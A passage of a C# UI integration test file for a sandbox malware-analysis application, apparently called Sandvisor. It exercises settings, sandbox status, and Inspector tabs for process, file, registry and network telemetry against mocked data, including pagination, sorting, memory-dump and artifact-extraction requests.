using System.Collections.Frozen;
using System.Globalization;
using System.IO.Compression;
using System.IO.Pipes;
using System.Reflection;
using System.Security.Cryptography;
using System.Security.Principal;
using System.Text.Json;
using System.Text.Json.Serialization;
using System.Text.RegularExpressions;
using Avalonia;
using Avalonia.Controls;
using Avalonia.Controls.Primitives;
using Avalonia.Headless;
using Avalonia.Headless.XUnit;
using Avalonia.Input;
using Avalonia.Input.Raw;
using Avalonia.Layout;
using Avalonia.Media;
using Avalonia.Media.Imaging;
using Avalonia.Platform.Storage;
using Avalonia.Threading;
using Avalonia.VisualTree;
using Microsoft.Data.Sqlite;
using Microsoft.Win32;
using Sandvisor.App;
using Sandvisor.App.Controls;
using Sandvisor.App.Localization;
using Sandvisor.App.Rail;
using Sandvisor.App.Services;
using Sandvisor.App.Tray;
using Sandvisor.App.ViewModels;
using Sandvisor.App.Views;
using Sandvisor.Service.Ipc;
using Sandvisor.Core.Detection;
using Sandvisor.Core.Diagnostics;
using Sandvisor.Core.Interop;
using Sandvisor.Core.Localization;
using Sandvisor.Core.Models;
using Sandvisor.Core.Protocols;
using Sandvisor.Core.Software;
using Sandvisor.Core.Shell;
using Sandvisor.Core.Skills;
using Sandvisor.Core.Storage;
using Sandvisor.Core.Updates;
using Sandvisor.GuestAgent.Services;
using Sandvisor.Tests.Helpers;
using Sandvisor.UI.Controls;
using Xunit;

using Sandvisor.Tests.Helpers.Ui;

namespace Sandvisor.Tests.Integration.Ui;

[Trait("Category", "Ui")]
public sealed class InspectorUiTests : AvaloniaUiTestBase
{
    [AvaloniaFact]
    public async Task V140InspectorBehaviorGraphTablesPaginationSandboxStatusAndTemplateDefaults()
    {
        SandvisorLocalizer.SetLanguage(SandvisorLocalizer.SimplifiedChineseLanguageCode);
        string? screenshotDir = Environment.GetEnvironmentVariable("SANDVISOR_CAPTURE_SCREENSHOTS");

        SandvisorStateDocument seed = CreateSeedState("zh-CN");
        var backend = new RecordingBackendClient(seed, CreateSeedRunning());
        SandboxTelemetrySnapshot reviewSnapshot = CreateRichTelemetrySnapshot(ReviewSandboxId, "7-Zip Review Lab", isRunning: true);
        backend.SetTelemetry(ReviewSandboxId, reviewSnapshot);
        backend.SetTelemetry(DevSandboxId, CreateStoppedTelemetrySnapshot(DevSandboxId, "Dev Workspace"));

        using var rail = new RecordingRailSessionController();
        using var viewModel = new MainViewModel(backend, rail);
        viewModel.Inspector.SearchDebounceDelay = TimeSpan.Zero;
        var window = new MainWindow(viewModel, ownsViewModel: false, enableBackgroundPolling: false);
        window.Show();
        try
        {
            await viewModel.RefreshStateAsync();
            PumpUi(window);

            // 1. Settings -> Template Editor Defaults real-time auto-save + custom network dialog + screenshot.
            viewModel.NavigateSettingsCommand.Execute(null);
            PumpUi(window);

            SettingsView settingsView = FindSingleDescendant<SettingsView>(window);
            InfoTip templateDefaultsTip = Assert.Single(
                settingsView.GetVisualDescendants().OfType<InfoTip>(),
                tip => string.Equals(tip.Tip, Loc.Instance.TipSettingsTemplateDefaults, StringComparison.Ordinal));
            Assert.True(templateDefaultsTip.IsVisible);
            Assert.False(string.IsNullOrWhiteSpace(templateDefaultsTip.Tip));

            Assert.Equal("v1.0.0-beta.1", SettingsViewModel.FormatVersionDisplay("1.0.0-beta.1+abc123", new Version(1, 0, 0, 0)));
            Assert.Equal("v1.2.3", SettingsViewModel.FormatVersionDisplay("v1.2.3+deadbeef", new Version(1, 2, 3, 0)));
            Assert.Equal("v2.0.1", SettingsViewModel.FormatVersionDisplay(null, new Version(2, 0, 1, 0)));

            Assert.Equal(4, viewModel.Settings.TemplateCpuOption?.Value);
            Assert.Equal(4, viewModel.Settings.TemplateMemoryGbOption?.Value);
            Assert.Equal(NetworkIsolationMode.InternetOnly, viewModel.Settings.TemplateNetworkMode);
            Assert.Equal(Loc.Instance.HomePrefCustomNet, viewModel.Settings.TemplateCustomNetworkButtonLabel);
            Assert.Null(viewModel.Settings.TemplateCustomNetworkButtonTooltip);
            Assert.Equal(ClipboardMode.Bidirectional, viewModel.Settings.SelectedTemplateClipboard?.Value);

            viewModel.Settings.TemplateCpuOption = viewModel.Settings.CpuOptions.Single(c => c.Value == 8);
            viewModel.Settings.TemplateMemoryGbOption = viewModel.Settings.MemoryGbOptions.Single(m => m.Value == 8);
            viewModel.Settings.SelectedTemplateClipboard = viewModel.Settings.ClipboardOptions.Single(c => c.Value == ClipboardMode.HostToGuestOnly);

            await viewModel.Settings.SetTemplateNetworkCustomCommand.ExecuteAsync(null);
            PumpUi(window);
            Assert.True(viewModel.IsCustomNetworkDialogOpen);

            viewModel.CustomNetworkDialog.NetworkEditor.SelectModeCommand.Execute("StandardNat");
            viewModel.CustomNetworkDialog.NetworkEditor.NewRuleRemotePrefix = "10.20.30.0/24";
            viewModel.CustomNetworkDialog.NetworkEditor.NewRuleRemotePorts = "443,8443";
            viewModel.CustomNetworkDialog.NetworkEditor.AddWhitelistRuleCommand.Execute(null);
            viewModel.CustomNetworkDialog.ApplyCommand.Execute(null);
            await viewModel.Settings.WaitForPendingSaveAsync();
            PumpUi(window);

            Assert.False(viewModel.IsCustomNetworkDialogOpen);
            Assert.Equal(NetworkIsolationMode.StandardNat, viewModel.Settings.TemplateNetworkMode);
            Assert.NotNull(viewModel.Settings.TemplateCustomNetworkProfile);
            Assert.Equal(NetworkIsolationMode.StandardNat, viewModel.Settings.TemplateCustomNetworkProfile.Mode);
            NetworkWhitelistRule templateVmRule = Assert.Single(viewModel.Settings.TemplateCustomNetworkProfile.WhitelistRules!);
            Assert.Equal("10.20.30.0/24", templateVmRule.RemoteAddressPrefix);
            Assert.Equal("443,8443", templateVmRule.RemotePorts);
            Assert.Equal(
                Loc.Instance.HomeCustomNetSummaryNat,
                viewModel.Settings.TemplateCustomNetworkButtonLabel);
            Assert.Equal(
                Loc.Instance.NetworkModeStandardNatTitle,
                viewModel.Settings.TemplateCustomNetworkButtonTooltip);

            SandvisorGlobalSettings savedTplSettings = backend.SentRequests.Last(r => r.Command == IpcCommands.UpdateSettings).Settings!;
            Assert.Equal(Math.Min(8, Environment.ProcessorCount), savedTplSettings.TemplateProcessorCount);
            Assert.Equal(8192, savedTplSettings.TemplateMemoryLimitMb);
            Assert.Equal(NetworkIsolationMode.StandardNat, savedTplSettings.TemplateNetworkMode);
            Assert.NotNull(savedTplSettings.TemplateCustomNetworkProfile);
            Assert.Equal(NetworkIsolationMode.StandardNat, savedTplSettings.TemplateCustomNetworkProfile.Mode);
            NetworkWhitelistRule persistedTplRule = Assert.Single(savedTplSettings.TemplateCustomNetworkProfile.WhitelistRules!);
            Assert.Equal("10.20.30.0/24", persistedTplRule.RemoteAddressPrefix);
            Assert.Equal("443,8443", persistedTplRule.RemotePorts);
            Assert.Equal(ClipboardMode.HostToGuestOnly, savedTplSettings.TemplateClipboardMode);

            ScrollViewer? settingsScroll = FindSingleDescendant<SettingsView>(window).FindControl<ScrollViewer>("SettingsScrollViewer");
            Assert.NotNull(settingsScroll);
            settingsScroll.Offset = new Vector(0, 620);
            PumpUi(window);
            viewModel.Notifications.Clear();
            CaptureIfRequested(window, screenshotDir, "v140-settings-tpl-defaults.png");

            // 2. Sandboxes -> FIRST Tab Status (Proposal A Live Sparkline Metrics + OpenSelectedInInspectorCommand) + screenshot.
            viewModel.NavigateSandboxesCommand.Execute(null);
            viewModel.Sandboxes.SelectSandboxById(ReviewSandboxId);
            await viewModel.Sandboxes.RefreshSelectedRuntimeMetricsAsync();
            PumpUi(window);

            Assert.Equal(SandboxDetailTab.Status, viewModel.Sandboxes.SelectedDetailTab);
            Assert.True(viewModel.Sandboxes.IsTabStatus);
            Assert.True(viewModel.Sandboxes.ShowStatusLiveDashboard);
            Assert.Equal("74", viewModel.Sandboxes.StatusProcessesDisplay);
            Assert.Equal("12", viewModel.Sandboxes.StatusConnectionsDisplay);
            Assert.Equal("18%", viewModel.Sandboxes.StatusCpuPrimaryText);
            Assert.Single(viewModel.Sandboxes.StatusCpuSeries);

            // Second sample appends cleanly to bounded sparkline history.
            await viewModel.Sandboxes.RefreshSelectedRuntimeMetricsAsync();
            PumpUi(window);
            Assert.Equal(2, viewModel.Sandboxes.StatusCpuSeries.Count);

            SandboxesView sandboxesView = FindSingleDescendant<SandboxesView>(window);
            List<string> sandboxTabLabels = sandboxesView
                .GetVisualDescendants()
                .OfType<Button>()
                .Where(b => b.Classes.Contains("TabBtn"))
                .Select(b => b.Content?.ToString() ?? string.Empty)
                .ToList();
            Assert.Equal(6, sandboxTabLabels.Count);
            Assert.Equal(Loc.Instance.SandboxesTabStatus, sandboxTabLabels[0]);

            AssertNoJargonInVisibleText(sandboxesView);
            CaptureIfRequested(window, screenshotDir, "v140-sandbox-status.png");

            // Clicking "Open in Inspector ->" navigates to Inspector with same sandbox pre-selected.
            viewModel.Sandboxes.OpenSelectedInInspectorCommand.Execute(null);
            await viewModel.Inspector.RefreshTelemetryAsync();
            PumpUi(window);

            Assert.Equal(NavigationSection.Inspector, viewModel.CurrentSection);
            Assert.True(viewModel.IsInspectorSelected);
            Assert.Equal(ReviewSandboxId, viewModel.Inspector.SelectedSandbox?.SandboxId);

            // 3. Inspector exact 10 flattened top-level tabs (Timeline removed, Events 6 sub-tabs promoted) + plain sandbox dropdown names.
            InspectorView inspectorView = FindSingleDescendant<InspectorView>(window);
            List<string> inspectorTabLabels = inspectorView
                .GetVisualDescendants()
                .OfType<Button>()
                .Where(b => b.Classes.Contains("InspectorNavTab"))
                .Select(b => b.GetVisualDescendants().OfType<TextBlock>().FirstOrDefault()?.Text ?? string.Empty)
                .ToList();
            Assert.Equal(
                [
                    Loc.Instance.InspectorEventsSubSignals,
                    Loc.Instance.InspectorTabAnalysis,
                    Loc.Instance.InspectorTabReport,
                    Loc.Instance.InspectorTabGraph,
                    Loc.Instance.InspectorTabArtifacts,
                    Loc.Instance.InspectorEventsSubProcess,
                    Loc.Instance.InspectorEventsSubFiles,
                    Loc.Instance.InspectorEventsSubRegistry,
                    Loc.Instance.InspectorEventsSubNetwork,
                    Loc.Instance.InspectorEventsSubApi,
                ],
                inspectorTabLabels);

            Assert.All(viewModel.Inspector.Sandboxes, s =>
            {
                Assert.DoesNotContain("Live", s.Name, StringComparison.OrdinalIgnoreCase);
                Assert.DoesNotContain("Offline", s.Name, StringComparison.OrdinalIgnoreCase);
            });

            // 4. Graph Tab: nodes + edges, filter chips, reset layout, poll stability, zero-CPU idle timer vs active drag timer, node selection -> detail drawer + DumpProcessMemory + Light/Dark screenshots.
            Assert.Equal(InspectorTab.Signals, viewModel.Inspector.SelectedTab);
            Assert.NotEmpty(viewModel.Inspector.ActiveTabPresets);
            viewModel.Inspector.SelectTabGraphCommand.Execute(null);
            PumpUi(window);

            Assert.True(viewModel.Inspector.IsTabGraph);
            Assert.True(viewModel.Inspector.HasGraphNodes);
            Assert.NotEmpty(viewModel.Inspector.GraphModel.Edges);

            // Identical ApplySnapshot poll (new instance with same content) must not replace GraphModel reference.
            BehaviorGraphModel graphBeforePoll = viewModel.Inspector.GraphModel;
            backend.SetTelemetry(
                ReviewSandboxId,
                reviewSnapshot with
                {
                    Processes = [.. reviewSnapshot.Processes],
                    Files = [.. reviewSnapshot.Files],
                    Registry = [.. reviewSnapshot.Registry],
                    Network = [.. reviewSnapshot.Network],
                });
            await viewModel.Inspector.RefreshTelemetryAsync();
            PumpUi(window);
            Assert.Same(graphBeforePoll, viewModel.Inspector.GraphModel);

            // BehaviorGraphCanvas physics timer MUST stay false at rest (0% idle CPU even when EnableAnimations == true),
            // start during active node drag/collision physics, and stop immediately when leaving Graph tab.
            BehaviorGraphCanvas graphCanvas = FindSingleDescendant<BehaviorGraphCanvas>(inspectorView);
            Assert.True(viewModel.Inspector.IsAnimationEnabled);
            Assert.False(graphCanvas.IsAnimationTimerRunning);

            BehaviorGraphNode dragProbeNode = viewModel.Inspector.GraphModel.Nodes.First(n => n.Kind == BehaviorGraphNodeKind.Process && n.IsRoot);
            Point? dragCanvasOrigin = graphCanvas.TranslatePoint(new Point(0, 0), window);
            Assert.NotNull(dragCanvasOrigin);
            Point dragProbeStart = dragCanvasOrigin.Value + graphCanvas.WorldToScreen(dragProbeNode.CurrentPosition);
            Point dragProbeMove = dragProbeStart + new Point(18, 12);
            window.MouseDown(dragProbeStart, MouseButton.Left, RawInputModifiers.None);
            window.MouseMove(dragProbeMove, RawInputModifiers.None);
            PumpUi(window);
            Assert.True(graphCanvas.IsAnimationTimerRunning);

            viewModel.Inspector.SelectTabFilesCommand.Execute(null);
            PumpUi(window);
            Assert.False(graphCanvas.IsAnimationTimerRunning);
            window.MouseUp(dragProbeMove, MouseButton.Left, RawInputModifiers.None);
            PumpUi(window);

            viewModel.Inspector.SelectTabGraphCommand.Execute(null);
            PumpUi(window);
            Assert.False(graphCanvas.IsAnimationTimerRunning);

            int fullNodeCount = viewModel.Inspector.GraphModel.Nodes.Count;
            viewModel.Inspector.ToggleGraphFilesCommand.Execute(null);
            Assert.True(viewModel.Inspector.GraphModel.Nodes.Count < fullNodeCount);
            viewModel.Inspector.ToggleGraphFilesCommand.Execute(null);
            Assert.Equal(fullNodeCount, viewModel.Inspector.GraphModel.Nodes.Count);

            int resetVersionBefore = viewModel.Inspector.GraphLayoutResetVersion;
            viewModel.Inspector.ResetGraphLayoutCommand.Execute(null);
            Assert.Equal(resetVersionBefore + 1, viewModel.Inspector.GraphLayoutResetVersion);

            // Select an alive process node -> opens right-side 348px Detail Drawer with DumpProcessMemory action.
            BehaviorGraphNode procNode = viewModel.Inspector.GraphModel.Nodes.First(
                n => n.Kind == BehaviorGraphNodeKind.Process && n.Payload is TelemetryProcessRecord { IsAlive: true, ProcessId: 3180 });
            viewModel.Inspector.SelectGraphNode(procNode);
            PumpUi(window);

            Assert.True(viewModel.Inspector.HasDetailDrawer);
            Assert.True(viewModel.Inspector.SelectedDetail!.CanDumpMemory);
            Border? detailDrawer = inspectorView.FindControl<Border>("InspectorDetailDrawer");
            Assert.NotNull(detailDrawer);
            Assert.True(detailDrawer.IsVisible);
            Assert.InRange(detailDrawer.Width, 300, 380);

            viewModel.Notifications.Clear();
            CaptureIfRequested(window, screenshotDir, "v140-inspector-graph-light.png");

            viewModel.Settings.SetThemeDarkCommand.Execute(null);
            await viewModel.Settings.WaitForPendingSaveAsync();
            PumpUi(window);
            viewModel.Notifications.Clear();
            CaptureIfRequested(window, screenshotDir, "v140-inspector-graph-dark.png");

            viewModel.Settings.SetThemeLightCommand.Execute(null);
            await viewModel.Settings.WaitForPendingSaveAsync();
            PumpUi(window);

            // Live language switch + RefreshLocalizedText() updates GraphModel node sublabels, and en-US Top Bar has zero clipping with 348px Detail Drawer open at 1160x700 and 820x560.
            SandvisorLocalizer.SetLanguage(SandvisorLocalizer.EnglishLanguageCode);
            viewModel.Inspector.RefreshLocalizedText();
            PumpUi(window);

            Assert.Contains(
                viewModel.Inspector.GraphModel.Nodes,
                n => n.Kind == BehaviorGraphNodeKind.File && string.Equals(n.SubLabel, "Created", StringComparison.Ordinal));
            Assert.Contains(
                viewModel.Inspector.GraphModel.Nodes,
                n => n.Kind == BehaviorGraphNodeKind.Registry && string.Equals(n.SubLabel, "Persistence", StringComparison.Ordinal));

            Button? offlineScanBtn = inspectorView.FindControl<Button>("OfflineScanButton");
            Assert.NotNull(offlineScanBtn);

            Point? scanRight1160 = offlineScanBtn.TranslatePoint(new Point(offlineScanBtn.Bounds.Width, 0), inspectorView);
            Assert.NotNull(scanRight1160);
            Assert.True(
                scanRight1160.Value.X <= inspectorView.Bounds.Width + 0.5,
                $"OfflineScanButton clipped at 1160x700: right={scanRight1160.Value.X:F1}, viewWidth={inspectorView.Bounds.Width:F1}");

            window.Width = 820;
            window.Height = 560;
            PumpUi(window);

            Point? scanRight820 = offlineScanBtn.TranslatePoint(new Point(offlineScanBtn.Bounds.Width, 0), inspectorView);
            Assert.NotNull(scanRight820);
            Assert.True(
                scanRight820.Value.X <= inspectorView.Bounds.Width + 0.5,
                $"OfflineScanButton clipped at 820x560: right={scanRight820.Value.X:F1}, viewWidth={inspectorView.Bounds.Width:F1}");

            window.Width = 1160;
            window.Height = 700;
            SandvisorLocalizer.SetLanguage(SandvisorLocalizer.SimplifiedChineseLanguageCode);
            viewModel.Inspector.RefreshLocalizedText();
            PumpUi(window);

            Assert.Contains(
                viewModel.Inspector.GraphModel.Nodes,
                n => n.Kind == BehaviorGraphNodeKind.File && string.Equals(n.SubLabel, "新建", StringComparison.Ordinal));

            // DumpProcessMemory sends IPC with target PID and pops Toast.
            await viewModel.Inspector.DumpProcessMemoryCommand.ExecuteAsync(null);
            PumpUi(window);
            IpcRequest dumpReq = Assert.Single(backend.SentRequests, r => r.Command == IpcCommands.DumpProcessMemory);
            Assert.Equal(ReviewSandboxId, dumpReq.DumpProcessMemory?.SandboxId);
            Assert.Equal(3180, dumpReq.DumpProcessMemory?.ProcessId);
            Assert.EndsWith(".dmp", dumpReq.DumpProcessMemory?.OutputFilePath, StringComparison.OrdinalIgnoreCase);

            // 5. Process Tree Tab: ALL 5 columns sortable + search + filter.
            viewModel.Inspector.CloseDetailDrawerCommand.Execute(null);
            viewModel.Inspector.SelectTabProcessTreeCommand.Execute(null);
            PumpUi(window);

            foreach (string col in new[] { "Pid", "ImageName", "ParentPid", "Status", "StartedAt" })
            {
                viewModel.Inspector.SortProcessesByCommand.Execute(col);
                Assert.False(viewModel.Inspector.ProcessSortDescending);
                viewModel.Inspector.SortProcessesByCommand.Execute(col);
                Assert.True(viewModel.Inspector.ProcessSortDescending);
            }

            Assert.Contains("↓", viewModel.Inspector.ProcHeaderStarted, StringComparison.Ordinal);

            viewModel.Inspector.ApplyFilterPresetCommand.Execute(
                viewModel.Inspector.ActiveTabPresets.Single(p => p.Key == "Exited"));
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            Assert.True(viewModel.Inspector.HasActiveTabFilters);
            Assert.NotEmpty(viewModel.Inspector.PagedProcesses);
            Assert.All(viewModel.Inspector.PagedProcesses, r => Assert.False(r.IsAlive));
            viewModel.Inspector.ClearTabFilters(TelemetryPageTab.ProcessTree);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            Assert.False(viewModel.Inspector.HasActiveTabFilters);
            viewModel.Inspector.ProcessSearchText = "powershell";
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            Assert.Equal(2, viewModel.Inspector.PagedProcesses.Count);
            viewModel.Inspector.ProcessSearchText = "certutil";
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            Assert.Single(viewModel.Inspector.PagedProcesses);
            viewModel.Inspector.ProcessSearchText = string.Empty;
            await viewModel.Inspector.WaitForPendingPageQueryAsync();

            // 6. Files Tab: "Created" -> "新建", 500/page virtualized pagination (Page 1 -> Page 2), ALL 6 columns sortable, search + filter, Extract single & all + screenshot.
            viewModel.Inspector.SelectTabFilesCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);

            Assert.Equal(InspectorTab.Files, viewModel.Inspector.SelectedTab);
            Assert.Equal(62, viewModel.Inspector.PagedFiles.Count);
            Assert.Equal(1, viewModel.Inspector.ActivePage);
            Assert.Equal(1, viewModel.Inspector.ActiveTotalPages);
            Assert.Equal(62, viewModel.Inspector.ActiveTotalCount);
            Assert.Contains(viewModel.Inspector.PagedFiles, f => string.Equals(f.ActionDisplay, "新建", StringComparison.Ordinal));
            Assert.DoesNotContain(viewModel.Inspector.PagedFiles, f => f.ActionDisplay.Contains("释放", StringComparison.Ordinal));

            // Exercise multi-page 500-row virtualized paging (512 files -> Page 1: 500, Page 2: 12 -> Page 1: 500).
            List<TelemetryFileEvent> bulkFiles = [.. reviewSnapshot.Files];
            for (int f = 63; f <= 512; f++)
            {
                bulkFiles.Add(new TelemetryFileEvent(
                    Sequence: f,
                    TimestampUtc: DateTimeOffset.UtcNow.AddSeconds(-600 + f),
                    Action: "Modified",
                    Path: $@"C:\Users\admin\AppData\Local\Temp\bulk_{f:000}.tmp",
                    ProcessName: "7z2409-x64.exe",
                    ProcessId: 2048,
                    SizeBytes: 512,
                    Sha256: null,
                    CanExtract: false));
            }

            backend.SetTelemetry(ReviewSandboxId, reviewSnapshot with { Files = bulkFiles, LastSequence = 1000 });
            await viewModel.Inspector.RefreshTelemetryActionCommand.ExecuteAsync(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);

            Assert.Equal(500, viewModel.Inspector.PagedFiles.Count);
            Assert.Equal(1, viewModel.Inspector.ActivePage);
            Assert.Equal(2, viewModel.Inspector.ActiveTotalPages);
            Assert.Equal(512, viewModel.Inspector.ActiveTotalCount);
            Assert.False(viewModel.Inspector.CanGoPreviousPage);
            Assert.True(viewModel.Inspector.CanGoNextPage);

            viewModel.Inspector.NextPageCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);
            Assert.Equal(2, viewModel.Inspector.ActivePage);
            Assert.Equal(12, viewModel.Inspector.PagedFiles.Count);
            Assert.True(viewModel.Inspector.CanGoPreviousPage);
            Assert.False(viewModel.Inspector.CanGoNextPage);

            viewModel.Inspector.PreviousPageCommand.Execute(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);
            Assert.Equal(1, viewModel.Inspector.ActivePage);
            Assert.Equal(500, viewModel.Inspector.PagedFiles.Count);

            backend.SetTelemetry(ReviewSandboxId, reviewSnapshot);
            await viewModel.Inspector.RefreshTelemetryActionCommand.ExecuteAsync(null);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            PumpUi(window);

            foreach (string col in new[] { "Timestamp", "Action", "Path", "Process", "Size", "Sequence" })
            {
                viewModel.Inspector.SortFilesByCommand.Execute(col);
                Assert.False(viewModel.Inspector.FileSortDescending);
                viewModel.Inspector.SortFilesByCommand.Execute(col);
                Assert.True(viewModel.Inspector.FileSortDescending);
            }

            // Reset to Sequence asc, select extractable file row -> detail drawer + ExtractSingleArtifact + ExtractAllArtifacts + screenshot.
            viewModel.Inspector.SortFilesByCommand.Execute("Sequence");
            Assert.False(viewModel.Inspector.FileSortDescending);
            InspectorFileRow extractableRow = viewModel.Inspector.PagedFiles.First(f => f.CanExtract);
            viewModel.Inspector.SelectFileRowCommand.Execute(extractableRow);
            PumpUi(window);
            Assert.True(viewModel.Inspector.HasDetailDrawer);
            Assert.True(viewModel.Inspector.SelectedDetail!.CanExtractArtifact);

            viewModel.Notifications.Clear();
            CaptureIfRequested(window, screenshotDir, "v140-inspector-files.png");

            await viewModel.Inspector.ExtractSingleArtifactCommand.ExecuteAsync(null);
            await viewModel.Inspector.ExtractAllArtifactsCommand.ExecuteAsync(null);
            PumpUi(window);
            Assert.NotEmpty(viewModel.Notifications);
            Assert.All(viewModel.Notifications, static toast => Assert.Contains("infected", toast.Body, StringComparison.Ordinal));
            CaptureIfRequested(window, screenshotDir, "artifact-export-password-toast-light.png");

            List<IpcRequest> extractReqs = backend.SentRequests.Where(r => r.Command == IpcCommands.ExtractArtifacts).ToList();
            Assert.Equal(2, extractReqs.Count);
            Assert.Single(extractReqs[0].ExtractArtifacts!.GuestPaths!);
            Assert.Equal(extractableRow.Path, extractReqs[0].ExtractArtifacts!.GuestPaths![0]);
            Assert.Null(extractReqs[1].ExtractArtifacts!.GuestPaths);

            // Search + filter on Files.
            viewModel.Inspector.ApplyFilterPresetCommand.Execute(
                viewModel.Inspector.ActiveTabPresets.Single(p => p.Key == "Extractable"));
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            Assert.True(viewModel.Inspector.HasActiveTabFilters);
            Assert.NotEmpty(viewModel.Inspector.PagedFiles);
            Assert.All(viewModel.Inspector.PagedFiles, f => Assert.True(f.CanExtract));
            viewModel.Inspector.ClearTabFilters(TelemetryPageTab.Files);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            Assert.False(viewModel.Inspector.HasActiveTabFilters);
            viewModel.Inspector.FileSearchText = "updater.dll";
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            Assert.NotEmpty(viewModel.Inspector.PagedFiles);
            viewModel.Inspector.FileSearchText = string.Empty;
            await viewModel.Inspector.WaitForPendingPageQueryAsync();

            // Escape closes Inspector detail drawer cleanly.
            window.KeyPressQwerty(PhysicalKey.Escape, RawInputModifiers.None);
            PumpUi(window);
            Assert.False(viewModel.Inspector.HasDetailDrawer);

            // 7. Registry Tab: ALL 5 columns sortable + persistence filter + search.
            viewModel.Inspector.SelectTabRegistryCommand.Execute(null);
            PumpUi(window);
            foreach (string col in new[] { "Timestamp", "Action", "KeyPath", "Process", "Sequence" })
            {
                viewModel.Inspector.SortRegistryByCommand.Execute(col);
                Assert.False(viewModel.Inspector.RegistrySortDescending);
                viewModel.Inspector.SortRegistryByCommand.Execute(col);
                Assert.True(viewModel.Inspector.RegistrySortDescending);
            }

            viewModel.Inspector.ApplyFilterPresetCommand.Execute(
                viewModel.Inspector.ActiveTabPresets.Single(p => p.Key == "Persistence"));
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            Assert.True(viewModel.Inspector.HasActiveTabFilters);
            Assert.NotEmpty(viewModel.Inspector.PagedRegistry);
            Assert.All(viewModel.Inspector.PagedRegistry, r => Assert.True(r.IsPersistence));
            viewModel.Inspector.ClearTabFilters(TelemetryPageTab.Registry);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            Assert.False(viewModel.Inspector.HasActiveTabFilters);

            // 8. Network Tab: ALL 6 columns sortable + blocked filter + search.
            viewModel.Inspector.SelectTabNetworkCommand.Execute(null);
            PumpUi(window);
            foreach (string col in new[] { "Timestamp", "Protocol", "Destination", "Process", "Status", "Sequence" })
            {
                viewModel.Inspector.SortNetworkByCommand.Execute(col);
                Assert.False(viewModel.Inspector.NetworkSortDescending);
                viewModel.Inspector.SortNetworkByCommand.Execute(col);
                Assert.True(viewModel.Inspector.NetworkSortDescending);
            }

            viewModel.Inspector.ApplyFilterPresetCommand.Execute(
                viewModel.Inspector.ActiveTabPresets.Single(p => p.Key == "Blocked"));
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            Assert.True(viewModel.Inspector.HasActiveTabFilters);
            Assert.NotEmpty(viewModel.Inspector.PagedNetwork);
            Assert.All(viewModel.Inspector.PagedNetwork, n => Assert.True(n.IsBlocked));
            viewModel.Inspector.ClearTabFilters(TelemetryPageTab.Network);
            await viewModel.Inspector.WaitForPendingPageQueryAsync();
            Assert.False(viewModel.Inspector.HasActiveTabFilters);

            // 9. Offline scan disabled while running (with clear tooltip), enabled on stopped sandbox -> RunOfflineDiskScan IPC.
            Assert.False(viewModel.Inspector.CanRunOfflineScan);
            Assert.Equal(Loc.Instance.InspectorOfflineScanStopFirstTooltip, viewModel.Inspector.OfflineScanTooltip);

            viewModel.Inspector.SelectSandboxById(DevSandboxId);
            await viewModel.Inspector.RefreshTelemetryAsync();
            PumpUi(window);

            Assert.False(viewModel.Inspector.IsSelectedRunning);
            Assert.True(viewModel.Inspector.CanRunOfflineScan);

            await viewModel.Inspector.OfflineScanCommand.ExecuteAsync(null);
            PumpUi(window);

            IpcRequest scanReq = Assert.Single(backend.SentRequests, r => r.Command == IpcCommands.RunOfflineDiskScan);
            Assert.Equal(DevSandboxId, scanReq.SandboxId);
            Assert.True(viewModel.Inspector.HasExtractableFiles);

            // Verify zero engineering jargon anywhere in InspectorView visible text.
            AssertNoJargonInVisibleText(inspectorView);

            // 10. Template Maintenance session resolves TemplateClipboardMode from settings (e.g. Disabled).
            viewModel.NavigateSettingsCommand.Execute(null);
            viewModel.Settings.SelectedTemplateClipboard = viewModel.Settings.ClipboardOptions.Single(c => c.Value == ClipboardMode.Disabled);
            await viewModel.Settings.WaitForPendingSaveAsync();
            PumpUi(window);

            TemplateItemViewModel devTpl = viewModel.Library.Templates.Single(t => t.Id == DevTemplateId);
            await viewModel.Library.CloneTemplateCommand.ExecuteAsync(devTpl);
            PumpUi(window);

            TemplateItemViewModel clonedEditableTpl = viewModel.Library.Templates.First(t => t.CanEdit);
            await viewModel.Library.StartMaintenanceCommand.ExecuteAsync(clonedEditableTpl);
            PumpUi(window);

            RailLaunchCall maintLaunch = rail.LaunchCalls.Last();
            Assert.Equal($"maint-{clonedEditableTpl.Id}", maintLaunch.SandboxId);
            Assert.NotNull(maintLaunch.Redirection);
            Assert.Equal(ClipboardMode.Disabled, maintLaunch.Redirection.Clipboard);
        }
        finally
        {
            window.AllowExit = true;
            window.Close();
        }
    }

    [AvaloniaFact]
    public async Task V142ArtifactsTabInfiniteGraphViewportSettingsBehaviorToggleAndScreenshots()
    {
        SandvisorLocalizer.SetLanguage(SandvisorLocalizer.SimplifiedChineseLanguageCode);
        string? screenshotDir = Environment.GetEnvironmentVariable("SANDVISOR_CAPTURE_SCREENSHOTS");

        DateTimeOffset t0 = DateTimeOffset.UtcNow.AddMinutes(-2);
        SandvisorStateDocument seed = CreateSeedState("zh-CN");
        var backend = new RecordingBackendClient(seed, CreateSeedRunning());

        // Build snapshot specifically exercising Artifacts deduplication, transient .tmp exclusion, DiskDiff source, and >50 items pagination.
        SandboxTelemetrySnapshot baseSnap = CreateRichTelemetrySnapshot(ReviewSandboxId, "7-Zip Review Lab", isRunning: true);
        List<TelemetryFileEvent> artifactFiles = [];
        long seq = 1;

        // 1. Create + Modify same path (different casing) -> MUST merge into 1 row preserving "Created" + latest size/SHA-256/timestamp.
        artifactFiles.Add(new TelemetryFileEvent(
            seq++, t0.AddSeconds(1), "Created",
            @"C:\Users\admin\AppData\Roaming\AppCache\alpha_drop.dll",
            "installer.exe", 2048, 1024, null, CanExtract: true, TelemetrySource.LiveKernel));
        artifactFiles.Add(new TelemetryFileEvent(
            seq++, t0.AddSeconds(5), "Modified",
